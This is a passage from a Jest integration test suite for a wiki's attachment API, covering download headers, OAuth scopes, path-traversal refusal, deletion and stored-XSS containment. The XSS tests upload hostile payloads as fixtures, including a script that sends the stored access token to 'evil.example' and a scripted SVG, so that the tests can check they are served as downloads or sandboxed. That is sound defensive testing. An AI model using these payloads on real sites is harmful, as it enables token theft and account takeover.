      expect(res.body.error.code).toBe('ATTACHMENT_NOT_FOUND');
    });

    describe('404 ATTACHMENT_NOT_FOUND when the caller lacks grant on the page', () => {
      it('P-1 のmetadata / usage / raw・original・download streamの認可と応答維持', async () => {
        const id = await seedAttachment('download-grant-fail', 'pixel.png', 4 /* GRANT_OWNER */);

        const res = await request(app).get(`/api/attachments/${id}/download`).set(authHeaders(otherAccessToken));
        expect(res.status).toBe(404);
        expect(res.body.error.code).toBe('ATTACHMENT_NOT_FOUND');
      });
    });

    it('404 FILE_MISSING — not the placeholder — when the record exists but the stored file is gone', async () => {
      const id = await seedAttachment('download-enoent');
      const Attachment = crowi.model('Attachment');
      const stored = await Attachment.findById(id);
      const driver = crowi.getPlugins().active.storage;
      if (!driver) throw new Error('storage driver missing in test env');
      await driver.delete(stored.filePath);

      const res = await request(app).get(`/api/attachments/${id}/download`).set(authHeaders(accessToken));

      expect(res.status).toBe(404);
      expect(res.body.error.code).toBe('FILE_MISSING');
    });

    describe('serves the bytes as application/octet-stream with an attachment disposition, even for an image', () => {
      it('P-1 のmetadata / usage / raw・original・download streamの認可と応答維持', async () => {
        const id = await seedAttachment('download-octet-stream');

        const res = await request(app).get(`/api/attachments/${id}/download`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

        expect(res.status).toBe(200);
        // Never the stored MIME: this route hands over bytes, so it can never
        // be the one that serves a stored file inline.
        expect(res.headers['content-type']).toBe('application/octet-stream');
        expect(res.headers['content-disposition']).toBe(`attachment; filename*=UTF-8''pixel.png`);
        expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
      });
    });

    it('declares Content-Length from the recorded fileSize, so a cut-short delivery is detectable', async () => {
      // Without this header the node adapter fills in `content-length: 0`
      // when its preread collects nothing — which is what a read error
      // looks like — and the caller receives a well-formed empty 200 that
      // is indistinguishable from a genuinely empty file.
      const id = await seedAttachment('download-content-length');

      const res = await request(app).get(`/api/attachments/${id}/download`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-length']).toBe(String(pngBuffer.length));
      expect((res.body as Buffer).length).toBe(pngBuffer.length);
    });

    it('omits Content-Length for a legacy row whose fileSize was never recorded', async () => {
      const id = await seedAttachment('download-legacy-no-size');
      const Attachment = crowi.model('Attachment');
      await Attachment.updateOne({ _id: id }, { $set: { fileSize: 0 } });

      const res = await request(app).get(`/api/attachments/${id}/download`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      // A declared 0 would make the real bytes look like an overrun.
      expect(res.headers['content-length']).not.toBe('0');
      expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
    });

    it('percent-escapes the characters RFC 8187 reserves in the filename', async () => {
      const id = await seedAttachment('download-filename-escaping', "it's (1).png");

      const res = await request(app).get(`/api/attachments/${id}/download`).set(authHeaders(accessToken));

      expect(res.status).toBe(200);
      // `encodeURIComponent` leaves ' ( ) * alone; RFC 8187's `attr-char`
      // does not include them, so they must be escaped on top of it.
      expect(res.headers['content-disposition']).toBe(`attachment; filename*=UTF-8''it%27s%20%281%29.png`);
    });

    it('serves the ORIGINAL bytes even when a resized display derivative exists', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}download-ignores-display`, '# did');
      const wideJpeg = await createWideJpeg();
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', wideJpeg, { filename: 'wide.jpg', contentType: 'image/jpeg' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;
      const Attachment = crowi.model('Attachment');
      expect((await Attachment.findById(id))?.derivatives?.display?.mode).toBe('resized');

      const res = await request(app).get(`/api/attachments/${id}/download`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect((res.body as Buffer).equals(wideJpeg)).toBe(true);
    });

    it('403 INSUFFICIENT_SCOPE for a pages:read-only OAuth token', async () => {
      const id = await seedAttachment('download-scope-insufficient');
      const scoped = await createTestUser({
        name: 'Attach DL Scope Read',
        username: 'attachDownloadScopeRead',
        email: 'attach-download-scope-read@example.com',
      });
      const oauthToken = createJwtUtil(crowi).signOauthAccessToken({
        apiCredentialVersion: 1,
        user: scoped.user,
        scopes: ['pages:read'],
        clientId: 'crowi-cli',
      });

      const res = await request(app).get(`/api/attachments/${id}/download`).set(authHeaders(oauthToken));
      expect(res.status).toBe(403);
      expect(res.body.error.code).toBe('INSUFFICIENT_SCOPE');
    });

    it('200 for an attachments:read-scoped OAuth token — the scope the CLI asks for', async () => {
      const id = await seedAttachment('download-scope-sufficient');
      const scoped = await createTestUser({ name: 'Attach DL Scope Ok', username: 'attachDownloadScopeOk', email: 'attach-download-scope-ok@example.com' });
      const oauthToken = createJwtUtil(crowi).signOauthAccessToken({
        apiCredentialVersion: 1,
        user: scoped.user,
        scopes: ['attachments:read'],
        clientId: 'crowi-cli',
      });

      const res = await request(app).get(`/api/attachments/${id}/download`).set(authHeaders(oauthToken)).buffer(true).parse(bufferParser);
      expect(res.status).toBe(200);
      expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
    });

    it('401 for a cookie-only request — the cookie fallback covers the `<img>` delivery routes, not this one', async () => {
      const id = await seedAttachment('download-cookie-rejected');

      const res = await request(app).get(`/api/attachments/${id}/download`).set(cookieHeaders(accessToken));
      expect(res.status).toBe(401);
    });
  });

  describe('GET /api/attachments/by-key/:key (raw stream)', () => {
    const tmpFiles: string[] = [];

    afterEach(() => {
      // Best-effort cleanup of files we wrote into the storage-local rootDir.
      for (const p of tmpFiles.splice(0)) {
        try {
          fs.unlinkSync(p);
        } catch {
          /* ignore */
        }
      }
    });

    /**
     * The local storage driver writes to `<rootDir>/<key>`; in tests
     * `rootDir` is `uploadRoot`. We seed a profile-style file directly
     * through the driver so the test does not need to wire a full upload
     * flow.
     */
    const seedKey = async (key: string, contents: Buffer) => {
      const driver = crowi.getPlugins().active.storage;
      if (!driver) throw new Error('storage driver missing in test env');
      await driver.put(key, contents, { contentType: 'image/png' });
      // Track for cleanup if running against real filesystem (storage-local).
      const candidate = path.resolve(uploadRoot, key);
      tmpFiles.push(candidate);
    };

    const getByKey = (key: string, token: string) =>
      request(app)
        .get(`/api/attachments/by-key/${encodeURIComponent(key)}`)
        .set(authHeaders(token));

    it('returns 401 without auth', async () => {
      const res = await request(app).get('/api/attachments/by-key/user/anything.png');
      expect(res.status).toBe(401);
    });

    it('returns 403 for a non-profile-picture key (e.g. attachment/...)', async () => {
      const res = await request(app).get('/api/attachments/by-key/attachment/abc/foo.png').set(authHeaders(accessToken));
      expect(res.status).toBe(403);
      expect(res.body.error.code).toBe('FORBIDDEN_FOR_DELETE');
    });

    it('refuses a user/../attachment/... key', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}by-key-private`, '# secret', 4 /* GRANT_OWNER */);
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'secret.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const attachment = await crowi.model('Attachment').findById(upload.body.attachment._id);
      if (!attachment) throw new Error('uploaded attachment not found');
      const stored = path.resolve(uploadRoot, attachment.filePath);
      tmpFiles.push(stored);
      expect(fs.existsSync(stored)).toBe(true);
      expect(fs.existsSync(path.resolve(process.cwd(), 'data/uploads', attachment.filePath))).toBe(false);

      const res = await getByKey(`user/../${attachment.filePath}`, otherAccessToken);
      expect(res.status).toBe(403);
      expect(res.body.error.code).toBe('FORBIDDEN_FOR_DELETE');
    });

    it('streams profile pictures of every key shape the generator makes', async () => {
      // A fresh id per shape: `.png` and `.PNG` collide on a case-insensitive filesystem.
      for (const ext of ['png', 'PNG', '']) {
        const key = crowi.model('User').createUserPictureFilePath({ _id: new Types.ObjectId() }, ext);
        await seedKey(key, pngBuffer);

        const res = await getByKey(key, otherAccessToken).buffer(true).parse(bufferParser);
        expect(res.status).toBe(200);
        expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
      }

      const missing = await getByKey(`user/${new Types.ObjectId()}.png`, accessToken);
      expect(missing.status).toBe(404);
    });

    it('refuses keys outside the profile picture shape with one response', async () => {
      const id = new Types.ObjectId().toString();
      // [requested key, where the storage driver would find a file for it]
      const cases = [
        [`user/${id}/x.png`, `user/${id}/x.png`],
        ['user/abc.png', 'user/abc.png'],
        [`user/${id}.png/../x-${id}`, `user/x-${id}`],
        [`attachment/${id}/foo.png`, `attachment/${id}/foo.png`],
      ];
      const fetchAll = () =>
        Promise.all(
          cases.map(async ([key]) => {
            const res = await getByKey(key, accessToken);
            return { status: res.status, body: res.body };
          }),
        );

      const withoutFiles = await fetchAll();
      for (const [, location] of cases) await seedKey(location, pngBuffer);
      const withFiles = await fetchAll();

      expect(withoutFiles[0].status).toBe(403);
      expect(withoutFiles[0].body.error.code).toBe('FORBIDDEN_FOR_DELETE');
      for (const response of [...withoutFiles, ...withFiles]) expect(response).toEqual(withoutFiles[0]);
    });

    it('streams a profile picture for a user/<ObjectId>.<ext> key', async () => {
      const userKey = `user/${new Types.ObjectId().toString()}.png`;
      await seedKey(userKey, pngBuffer);

      const res = await request(app)
        .get(`/api/attachments/by-key/${encodeURIComponent(userKey)}`)
        .set(authHeaders(accessToken))
        .buffer(true)
        .parse((response, callback) => {
          const chunks: Buffer[] = [];
          response.on('data', (chunk: Buffer) => chunks.push(chunk));
          response.on('end', () => callback(null, Buffer.concat(chunks)));
          response.on('error', (err) => callback(err, Buffer.alloc(0)));
        });

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('image/png');
      const received = res.body as Buffer;
      expect(Buffer.isBuffer(received)).toBe(true);
      expect(received.equals(pngBuffer)).toBe(true);
    });

    it('returns 404 when the key does not exist', async () => {
      const res = await getByKey(`user/${new Types.ObjectId().toString()}.png`, accessToken);
      expect(res.status).toBe(404);
      expect(res.body.error.code).toBe('ATTACHMENT_NOT_FOUND');
    });
  });

  // RFC-0006 Phase 6 Sub-batch D restored this v1 `/files/<id>` compat
  // redirect on Hono (attachment-stream.ts). feature-api-v2-path-removal
  // Phase 3 flipped its target from `/api/v2/attachments/:id` to
  // `/api/attachments/:id`; this covers that redirect target directly.
  describe('GET /files/:id (legacy v1 compat redirect)', () => {
    it('redirects to /api/attachments/:id without requiring auth', async () => {
      const id = '000000000000000000000000';
      const res = await request(app).get(`/files/${id}`);
      expect(res.status).toBe(302);
      expect(res.headers.location).toBe(`/api/attachments/${id}`);
    });

    it('does not match a non-24-hex id', async () => {
      const res = await request(app).get('/files/not-an-object-id');
      expect(res.status).toBe(404);
    });
  });

  describe('attachment delivery — stored-XSS containment', () => {
    // The general page-attachment upload path records the multipart client's
    // SELF-DECLARED `file.type` as `fileFormat` with no allowlist (the MIME
    // allowlist only covers the editor paste/dnd intents), and delivery used to
    // echo that value straight back as `Content-Type` with
    // `Content-Disposition: inline`. On the recommended same-origin topology
    // (web rewrites `/api/*` to the api) that let any user with edit rights
    // execute HTML on the wiki's own origin and read the JWT out of
    // localStorage. Containment therefore has to live on the DELIVERY side, so
    // that attachments already stored with a hostile `fileFormat` are covered
    // too — validating only future uploads would leave them exploitable.

    /** Upload `body` to a fresh page under `slug` declaring `contentType`, return the attachment id. */
    const uploadDeclaring = async (slug: string, body: Buffer, filename: string, contentType: string): Promise<string> => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}${slug}`, '# x');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', body, { filename, contentType });
      expect(upload.status).toBe(200);
      return upload.body.attachment._id as string;
    };

    it('does not serve a text/html attachment inline as text/html', async () => {
      const html = Buffer.from('<script>fetch("https://evil.example/?t="+localStorage.getItem("crowi:accessToken"))</script>');
      const id = await uploadDeclaring(`xss-html-${Date.now()}`, html, 'payload.html', 'text/html');

      const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('application/octet-stream');
      expect(res.headers['content-disposition']).toMatch(/^attachment;/);
      expect(res.headers['x-content-type-options']).toBe('nosniff');
    });

    it('keeps delivering an ingested artifact attachment as a download from this origin', async () => {
      jest.spyOn(crowi, 'getArtifactDeliveryEnv').mockReturnValue({ artifactOrigin: 'https://artifacts.test', crowiOrigin: 'http://localhost:13001' });
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}xss-artifact-${Date.now()}`, '# x');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .field('artifact', 'true')
        .attach('file', Buffer.from('<p>widget</p>'), { filename: 'widget.html', contentType: 'text/html' });
      expect(upload.status).toBe(200);

      const res = await request(app).get(`/api/attachments/${upload.body.attachment._id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('application/octet-stream');
      expect(res.headers['content-disposition']).toMatch(/^attachment;/);
    });

    it('does not 500 on a corrupt non-string fileFormat (falls through to the safe branch)', async () => {
      // `fileFormat` is persisted data — a raw Mongo import or an old migration
      // can leave a non-string there, and the delivery policy must degrade
      // rather than throw (a 500 here would also be the one response shape that
      // most easily escapes the header middleware).
      const id = await uploadDeclaring(`xss-corrupt-${Date.now()}`, pngBuffer, 'pixel.png', 'image/png');
      const Attachment = crowi.model('Attachment');
      await Attachment.collection.updateOne({ _id: new Types.ObjectId(id) }, { $set: { fileFormat: 12345 } });

      const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('application/octet-stream');
      expect(res.headers['content-disposition']).toMatch(/^attachment;/);
    });

    // NOTE on scope: these assert the HTTP contract this handler controls — the
    // headers it emits. They do NOT execute the response in a browser, so the
    // downstream claim that a bare `sandbox` actually denies script and origin
    // access to an SVG loaded via `<object>`/`<embed>`/`<iframe>`/navigation is
    // NOT verified here. Proving that needs same-origin browser coverage in
    // `packages/e2e`, which is currently blocked on the dev-server distDir
    // isolation work; treat this as a known coverage gap, not as proven.
    it('sandboxes an SVG attachment instead of stripping its type (keeps <img> embeds working)', async () => {
      // `image/svg+xml` is allowlisted even on the VALIDATED editor paste path
      // (`UPLOAD_ALLOWED_MIME`), and uploaded SVG is never run through
      // `@crowi/svg-sanitize` — so an SVG IS a scriptable document here.
      // `Content-Disposition: attachment` alone would NOT contain it: the
      // renderer keeps raw `<object>`/`<embed>` (`known-tags.ts`), which load
      // an SVG into a real browsing context, and whether they honour
      // `Content-Disposition` is browser behaviour (cf. Firefox CVE-2025-6430)
      // rather than a guarantee. The bare `sandbox` CSP is the containment:
      // any document made from this response is scriptless and origin-opaque,
      // so there is no wiki origin left to read localStorage from. The type
      // survives because CSP is ignored on subresource loads, which is exactly
      // how uploaded SVGs are used (`<img src=...>` in a page body).
      const svg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>');
      const id = await uploadDeclaring(`xss-svg-${Date.now()}`, svg, 'payload.svg', 'image/svg+xml');

      const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('image/svg+xml');
      expect(res.headers['content-security-policy']).toBe('sandbox');
      expect(res.headers['x-content-type-options']).toBe('nosniff');
    });

    it('never sandboxes the download branch (a sandbox without allow-downloads blocks the download itself)', async () => {
      const id = await uploadDeclaring(`xss-dl-${Date.now()}`, Buffer.from('PKzip'), 'a.zip', 'application/zip');

      const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.headers['content-type']).toBe('application/octet-stream');
      expect(res.headers['content-disposition']).toMatch(/^attachment;/);
      expect(res.headers['content-security-policy']).toBeUndefined();
    });

    // feature-attachment-upload-policy AC: ".docx / .xlsx がアップロードでき、直接
    // 開くとダウンロードになる" — `INLINE_SAFE_MIME` is untouched by this feature
    // (out of scope), so office documents fall through to the same download
    // branch as any other non-allowlisted type, same as the `.zip` case above.
    it('delivers a .docx attachment as a download, not inline (INLINE_SAFE_MIME is unchanged by this feature)', async () => {
      const id = await uploadDeclaring(
        `docx-dl-${Date.now()}`,
        Buffer.from('PK stub docx bytes'),
        'report.docx',
        'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
      );

      const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('application/octet-stream');
      expect(res.headers['content-disposition']).toMatch(/^attachment;/);
    });

    it('delivers a .xlsx attachment as a download, not inline', async () => {
      const id = await uploadDeclaring(
        `xlsx-dl-${Date.now()}`,
        Buffer.from('PK stub xlsx bytes'),
        'sheet.xlsx',
        'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
      );

      const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('application/octet-stream');
      expect(res.headers['content-disposition']).toMatch(/^attachment;/);
    });

    it('cannot be pushed back onto the inline branch by decorating the declared type', async () => {
      // The allowlist is matched on the bare, lowercased type, so parameters,
      // casing and surrounding whitespace cannot smuggle `text/html` past it.
      for (const [i, declared] of ['text/html; charset=utf-8', 'TEXT/HTML', ' text/html '].entries()) {
        const id = await uploadDeclaring(`xss-variant-${i}-${Date.now()}`, Buffer.from('<script>alert(1)</script>'), 'p.html', 'image/png');
        const Attachment = crowi.model('Attachment');
        await Attachment.updateOne({ _id: id }, { $set: { fileFormat: declared } });

        const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

        expect(res.headers['content-type']).toBe('application/octet-stream');
        expect(res.headers['content-disposition']).toMatch(/^attachment;/);
      }
    });

    it('still serves a genuine image inline, with nosniff', async () => {
      const id = await uploadDeclaring(`xss-png-${Date.now()}`, pngBuffer, 'pixel.png', 'image/png');

      const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('image/png');
      expect(res.headers['content-disposition']).toMatch(/^inline;/);
      expect(res.headers['x-content-type-options']).toBe('nosniff');
      expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
    });

    it('sets nosniff on a CORS preflight too (the header middleware has to run outside CORS, which answers OPTIONS without calling next())', async () => {
      const res = await request(app).options('/api/attachments/000000000000000000000000').set('Origin', 'http://localhost:3000');

      expect(res.headers['x-content-type-options']).toBe('nosniff');
    });

    it('contains an attachment already stored with a hostile fileFormat (retroactive, not upload-time-only)', async () => {
      // Upload as a legitimate PNG, then rewrite `fileFormat` directly to
      // stand in for a row created before delivery-side containment existed.
      const id = await uploadDeclaring(`xss-legacy-${Date.now()}`, pngBuffer, 'pixel.png', 'image/png');
      const Attachment = crowi.model('Attachment');
      await Attachment.updateOne({ _id: id }, { $set: { fileFormat: 'text/html' } });

      const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('application/octet-stream');
      expect(res.headers['content-disposition']).toMatch(/^attachment;/);
    });

    it('applies the same containment on /original', async () => {
      const html = Buffer.from('<script>alert(1)</script>');
      const id = await uploadDeclaring(`xss-orig-${Date.now()}`, html, 'payload.html', 'text/html');

      const res = await request(app).get(`/api/attachments/${id}/original`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('application/octet-stream');
      expect(res.headers['content-disposition']).toMatch(/^attachment;/);
    });
  });

  describe('GET /api/attachments/:id/meta (single attachment metadata)', () => {
    /** Upload a PNG to a page and return its attachment id. */
    const uploadTo = async (pageId: string) => {
      const res = await request(app)
        .post(`/api/pages/${pageId}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(res.status).toBe(200);
      return res.body.attachment._id as string;
    };

    it('returns 401 without auth', async () => {
      const res = await request(app).get('/api/attachments/000000000000000000000000/meta');
      expect(res.status).toBe(401);
      expect(res.body.error.code).toBe('AUTHENTICATION_REQUIRED');
    });

    it('returns 400 for a malformed id', async () => {
      const res = await request(app).get('/api/attachments/not-an-objectid/meta').set(authHeaders(accessToken));
      expect(res.status).toBe(400);
      expect(res.body.error.code).toBe('INVALID_ATTACHMENT_ID');
    });

    it('returns 404 for a non-existent attachment', async () => {
      const res = await request(app).get('/api/attachments/000000000000000000000000/meta').set(authHeaders(accessToken));
      expect(res.status).toBe(404);
      expect(res.body.error.code).toBe('ATTACHMENT_NOT_FOUND');
    });

    describe('returns 404 (not 403) when the caller lacks grant on the owning page', () => {
      it('P-1 のmetadata / usage / raw・original・download streamの認可と応答維持', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}meta-private`, '# secret', 4 /* GRANT_OWNER */);
        const id = await uploadTo(page._id);

        const res = await request(app).get(`/api/attachments/${id}/meta`).set(authHeaders(otherAccessToken));
        expect(res.status).toBe(404);
        expect(res.body.error.code).toBe('ATTACHMENT_NOT_FOUND');
      });
    });

    it('shows a deleted uploader as the blank deleted user and a suspended one as usual', async () => {
      const User = crowi.model('User');
      const [deleted, suspended] = await Promise.all([
        createTestUser({ name: 'Attach Deleted', username: 'attachDeleted', email: 'attach-deleted@example.com' }),
        createTestUser({ name: 'Attach Suspended', username: 'attachSuspended', email: 'attach-suspended@example.com' }),
      ]);
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}gone-uploaders`, '# g');
      const upload = async (token: string) => {
        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(token))
          .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
        expect(res.status).toBe(200);
        return res.body.attachment._id as string;
      };
      const deletedId = await upload(deleted.accessToken);
      const suspendedId = await upload(suspended.accessToken);
      await User.collection.updateOne({ _id: deleted.user._id }, { $set: { status: User.STATUS_DELETED } });
      await User.collection.updateOne({ _id: suspended.user._id }, { $set: { status: User.STATUS_SUSPENDED } });

      const gone = await request(app).get(`/api/attachments/${deletedId}/meta`).set(authHeaders(accessToken));
      const stopped = await request(app).get(`/api/attachments/${suspendedId}/meta`).set(authHeaders(accessToken));

      expect(gone.status).toBe(200);
      expect(gone.body.creator).toMatchObject({ _id: String(deleted.user._id), name: '', username: '', email: '', deleted: true });
      expect(stopped.body.creator).toMatchObject({ _id: String(suspended.user._id), username: 'attachSuspended' });
      expect(stopped.body.creator).not.toHaveProperty('deleted');
    });

    describe('returns the attachment metadata for a viewer with grant', () => {
      it('P-1 のmetadata / usage / raw・original・download streamの認可と応答維持', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}meta-ok`, '# m');
        const id = await uploadTo(page._id);

        const res = await request(app).get(`/api/attachments/${id}/meta`).set(authHeaders(accessToken));
        expect(res.status).toBe(200);
        expect(res.body._id).toBe(id);
        expect(res.body.page).toBe(page._id);
        expect(res.body.fileFormat).toBe('image/png');
        expect(res.body.originalName).toBe('pixel.png');
        expect(res.body.creator._id).toBe(userId);
        expect(res.body.url).toBe(`/api/attachments/${id}`);
        // `inUse` is a page-scoped flag and is intentionally omitted from the
        // meta projection (a bare-id lookup has no page context).
        expect(res.body.inUse).toBeUndefined();
      });
    });
  });

  describe('DELETE /api/attachments/:id (remove)', () => {
    it('returns 401 without auth', async () => {
      const res = await request(app).delete('/api/attachments/000000000000000000000000');
      expect(res.status).toBe(401);
    });

    it('returns 400 for malformed ids', async () => {
      const res = await request(app).delete('/api/attachments/not-an-objectid').set(authHeaders(accessToken));
      expect(res.status).toBe(400);
      expect(res.body.error.code).toBe('INVALID_ATTACHMENT_ID');
    });

    it('returns 404 for non-existent attachments', async () => {
      const res = await request(app).delete('/api/attachments/000000000000000000000000').set(authHeaders(accessToken));
      expect(res.status).toBe(404);
      expect(res.body.error.code).toBe('ATTACHMENT_NOT_FOUND');
    });

    it('lets the creator delete the attachment (success)', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}delete-creator`, '# d');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);

      const id = upload.body.attachment._id;
      const res = await request(app).delete(`/api/attachments/${id}`).set(authHeaders(accessToken));
      expect(res.status).toBe(200);
      expect(res.body.success).toBe(true);

      const Attachment = crowi.model('Attachment');
      expect(await Attachment.findById(id)).toBeNull();
    });

    it('lets an admin delete an attachment owned by another user', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}delete-admin`, '# da');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);

      const id = upload.body.attachment._id;
      const res = await request(app).delete(`/api/attachments/${id}`).set(authHeaders(adminAccessToken));
      expect(res.status).toBe(200);
      expect(res.body.success).toBe(true);
    });

    it('lets any authenticated user delete an attachment they did not create (wiki policy)', async () => {
      // Wiki policy: deletion is open to any authenticated user who can view
      // the owning page — not restricted to creator / admin / grantedUsers.
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}delete-anyone`, '# dx');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);

      const id = upload.body.attachment._id;
      const res = await request(app).delete(`/api/attachments/${id}`).set(authHeaders(otherAccessToken));
      expect(res.status).toBe(200);
      expect(res.body.success).toBe(true);

      const Attachment = crowi.model('Attachment');
      expect(await Attachment.findById(id)).toBeNull();
    });

    it('feature-image-derivative-optimization: returns 500 REMOVE_FAILED when original deletion fails — row-delete-first contract unchanged, and derivative cleanup is still attempted', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}delete-original-fails`, '# do');
      const wideJpeg = await createWideJpeg({ r: 1, g: 2, b: 3 });
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', wideJpeg, { filename: 'wide.jpg', contentType: 'image/jpeg' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const Attachment = crowi.model('Attachment');
      const stored = await Attachment.findById(id);
      const originalKey = stored?.filePath as string;
      const derivativeKey = stored?.derivatives?.display?.filePath as string;
      expect(derivativeKey).toBeDefined();

      const driver = crowi.getPlugins().active.storage;
      if (!driver) throw new Error('storage driver missing in test env');
      const realDelete = driver.delete.bind(driver);
      const deleteSpy = jest.spyOn(driver, 'delete').mockImplementation(async (key: string) => {
        if (key === originalKey) throw new Error('simulated original delete failure');
        return realDelete(key);
      });

      try {
        const res = await request(app).delete(`/api/attachments/${id}`).set(authHeaders(accessToken));
        expect(res.status).toBe(500);
        expect(res.body.error.code).toBe('REMOVE_FAILED');
      } finally {
        deleteSpy.mockRestore();
      }

      // Row delete happened first regardless of the original storage failure.
      expect(await Attachment.findById(id)).toBeNull();
      // Derivative cleanup was still attempted despite the original delete failing.
      await expect(driver.get(derivativeKey)).rejects.toBeDefined();
    });
  });

  /**
   * feature-auth-cookie-fallback-scope AC-4 — `createAttachmentAuth`
   * accepts the `crowi.accessToken` cookie ONLY on GET/HEAD for the three
   * headerless delivery routes (by-id, by-id `/original`, by-key). Every
   * other `/attachments/*` route (upload / meta / delete / add) and a
   * malformed header on the delivery routes themselves stay header-only,
   * same as `createJwtAuth`.
   */
  describe('feature-auth-cookie-fallback-scope — cookie fallback scope (AC-4)', () => {
    it('GET /api/attachments/:id succeeds with a headerless cookie', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}cookie-by-id-get`, '# c1');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const res = await request(app).get(`/api/attachments/${id}`).set(cookieHeaders(accessToken)).buffer(true).parse(bufferParser);
      expect(res.status).toBe(200);
      expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
    });

    it('never takes the two-factor pre-auth cookie for the session cookie', async () => {
      const res = await request(app).get('/api/attachments/000000000000000000000000').set('Cookie', `crowi.preauth=${accessToken}`);
      expect(res.status).toBe(401);
    });

    it('HEAD /api/attachments/:id succeeds with a headerless cookie', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}cookie-by-id-head`, '# c2');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const res = await request(app).head(`/api/attachments/${id}`).set(cookieHeaders(accessToken));
      expect(res.status).toBe(200);
    });

    it('GET /api/attachments/:id/original succeeds with a headerless cookie', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}cookie-original-get`, '# c3');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

